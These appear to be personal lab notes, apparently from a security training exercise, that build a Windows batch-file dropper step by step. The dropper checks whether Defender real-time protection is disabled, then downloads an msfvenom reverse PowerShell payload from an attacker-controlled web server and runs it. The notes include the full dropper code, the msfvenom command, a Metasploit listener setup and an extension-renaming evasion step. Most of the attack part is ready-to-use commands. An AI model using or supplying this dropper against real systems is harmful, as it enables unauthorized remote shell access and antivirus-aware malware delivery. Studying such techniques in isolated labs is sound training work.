Window VM
1.Check Windows defender status
Go powershell
`Get-MpComputerStatus`
![0c2ad434f3abc0584af079acaa3cb35b.png](../../_resources/0c2ad434f3abc0584af079acaa3cb35b.png)
`Get-MpComputerStatus | Where-Object{$_.RealTimeProtectionEnabled -like 'False'}`
So if the code reture result meaning that the real time protection is diable.

This provide opportunity to create code.

2.Craft script
- open notepad
```
@ECHO off
powershell -Command "& {if (Get-MpComputerStatus | Where-Object{$_.RealTimeProtectionEnabled -like 'False'}) {write-host('No AV protection')}}"
pause
```
- Save it in .bat as extension and run
![9358b48c2920b277c30a8e65d0fd3a31.png](../../_resources/9358b48c2920b277c30a8e65d0fd3a31.png)

Parrot VM
3.Weaponisation
Proof of concept
In Parrot VM
- Ceate file in Parrot VM and start python webserver for victim to download file.
![441bd27136c1a121ad59619c24a8e81f.png](../../_resources/441bd27136c1a121ad59619c24a8e81f.png)
In Windows VM
- Download file from the webserver
`Invoke-WebRequest -URI http://192.168.234.137:8000/test.txt -OutFile c:\Windows\temp\test.txt`
![301abf968eaf2f0c873c17c01db4bdf1.png](../../_resources/301abf968eaf2f0c873c17c01db4bdf1.png)
And put this command into powershell code and run the bat file. 
Like this...
```
@ECHO off
powershell -Command "& {if (Get-MpComputerStatus | Where-Object{$_.RealTimeProtectionEnabled -like 'False'}) {write-host(Invoke-WebRequest -URI http://192.168.234.137:8000/test.txt -OutFile c:\Windows\temp\test.txt)}}"
pause
```
![ebcfc55888bb93014cf90e8ca47161a5.png](../../_resources/ebcfc55888bb93014cf90e8ca47161a5.png)
Now we finish a POV code of a bat file which is not malicious now. and we will change that next...

4.Create shell payload.
In Parrot box, generate payload with msfvenom
`msfvenom -p cmd/windows/reverse_powershell lhost=192.168.234.137 lport=8443 > shell.bat`
![0e1d467087968ca4f089ef095aee1803.png](../../_resources/0e1d467087968ca4f089ef095aee1803.png)
In Windows Box, modify code to 
```
@ECHO off
powershell -Command "& {if (Get-MpComputerStatus | Where-Object{$_.RealTimeProtectionEnabled -like 'False'}) {Invoke-WebRequest -URI http://192.168.234.137:8000/shell.bat -OutFile c:\Windows\temp\shell.bat)}}"
pause
```

If we run this command the shell.bat, the file will be put in temp folder. The file need to be executed by victim which is another step. To eliminate this step, we add ; following with command to allow the file to run automatically. like this `; c:\Windows\temp\shell.bat`
the revised code will be..
```
@ECHO off
powershell -Command "& {if (Get-MpComputerStatus | Where-Object{$_.RealTimeProtectionEnabled -like 'False'}) {Invoke-WebRequest -URI http://192.168.234.137:8000/shell.bat -OutFile c:\Windows\temp\shell.bat; c:\Windows\temp\shell.bat}}"
pause
```
![2d1c4c16328d8c65fc3b30ab948084f4.png](../../_resources/2d1c4c16328d8c65fc3b30ab948084f4.png)
Now Dopper has been completely created.

5.Establish listener which is our parrot box

```
sudo msfconsole -q
use exploit/multi/handler
set lhost 192.168.234.137
set lport 8443
run
```

Now the vm is ready to receive a call back from victim, once the victim execute the shell.bat.

6.Execute testing.bat
![abde029a6da6b642034bb238c2bbed20.png](../../_resources/abde029a6da6b642034bb238c2bbed20.png)
And Parrot box have gained access the Windows box.
![42a47b045b80db78a2f4aff1977069c5.png](../../_resources/42a47b045b80db78a2f4aff1977069c5.png)

7.Obfusicate the executable.\
Revise extension of the dropper from .bat to .txt
![7f677dda7a148e75377f11a9a6ef42fa.png](../../_resources/7f677dda7a148e75377f11a9a6ef42fa.png)
![d3d843ebc22f0f38ae2c3ca2ff44563a.png](../../_resources/d3d843ebc22f0f38ae2c3ca2ff44563a.png)
After that, execute it and gain session again.
![e64af7026b2dc65b666c4388fac48ad9.png](../../_resources/e64af7026b2dc65b666c4388fac48ad9.png)


